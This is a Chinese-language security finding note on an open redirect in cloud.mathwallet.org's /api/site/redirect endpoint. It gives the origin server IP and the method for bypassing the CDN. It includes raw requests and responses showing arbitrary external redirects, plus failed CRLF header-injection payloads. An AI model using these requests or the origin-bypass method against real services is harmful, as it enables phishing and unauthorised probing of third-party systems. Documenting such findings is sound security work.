# cloud.mathwallet.org /api/site/redirect — 开放跳转（绝对 URI 原样进 Location）

## 前置
- 旧 PHP 网关仍在源站：nginx/1.20.1 + PHP/7.4.0，源站 47.243.103.241:443。
- 公网 DNS 已 CNAME 到 CloudFront（返回停服公告），必须 raw CONNECT / --connect-to 到源站，并保持 TLS SNI 与 Host = cloud.mathwallet.org。
- 无需任何登录会话、Cookie、签名。
- 客户端：curl 或裸 CONNECT + TLS（本环境用 /opt/artex/data/tasks/235/i12473/tx.py 风格的 raw CONNECT 客户端，经平台代理出网）。

## 请求（HTTP/1.1，Connection: close，串行 ~3s 间隔）
### P0 基线：uri 为路径时被拼到固定上游主机
```
GET /api/site/redirect?uri=/account HTTP/1.1
Host: cloud.mathwallet.org
Connection: close
```
回显：
```
HTTP/1.1 302 Found
Location: http://api.maiziqianbao.net/account
Set-Cookie: PHPSESSID=<server-random>; path=/; HttpOnly
Content-Length: 0
Server: nginx/1.20.1
X-Powered-By: PHP/7.4.0
```

### P5 绝对外域 URL：原样下发 → 开放跳转成立
```
GET /api/site/redirect?uri=http://example.invalid/ HTTP/1.1
Host: cloud.mathwallet.org
Connection: close
```
回显：
```
HTTP/1.1 302 Found
Location: http://example.invalid/
Content-Length: 0
```

### P6 协议相对 URL：同样逃逸
```
GET /api/site/redirect?uri=//example.invalid/ HTTP/1.1
Host: cloud.mathwallet.org
Connection: close
```
回显：
```
HTTP/1.1 302 Found
Location: //example.invalid/
Content-Length: 0
```

## 判据
- 302 且 Location 的 host 等于传入 uri 的 host（非 api.maiziqianbao.net）→ 成立。
- body 恒空（Content-Length: 0），只读响应头。
- 全程未向 example.invalid 解析或发包（仅作字面值）。

## 边界与证否（同一入口，别重复踩）
### CRLF 响应头注入：不成立
```
uri=/account%0d%0aSet-Cookie:%20PHPSESSID=<chosen>
uri=/account%0aSet-Cookie:%20PHPSESSID=<chosen>
uri=/account%250d%250aSet-Cookie:%2520PHPSESSID=<chosen>
```
三种全部返回 `HTTP/1.1 200 OK`、Content-Length 0、**无 Location**，只下发一个新的服务器随机 host-only `PHPSESSID`；自选值从不出现 → 不存在响应头注入，也不能借 site/* 预置会话。

### @ 形式不逃逸
```
uri=@example.invalid/  →  302 Location: @example.invalid/   （浏览器按相对引用处理）
```

## 结论
- `/api/site/redirect` 的 Location 直接来自 uri，绝对 URL / 协议相对 URL 均可指向任意外域 → 开放跳转（low）。
- 利用面：借可信域名 cloud.mathwallet.org 做钓鱼落地或白名单绕过跳板；不涉及数据、会话或资金。
- 同一网关的相邻结论（同日同源站实测）：logout 恒返回 "succeed" 且不轮换/不清除 Set-Cookie，但服务端会话确被销毁（updateEmail 由 8001 → 8005）。
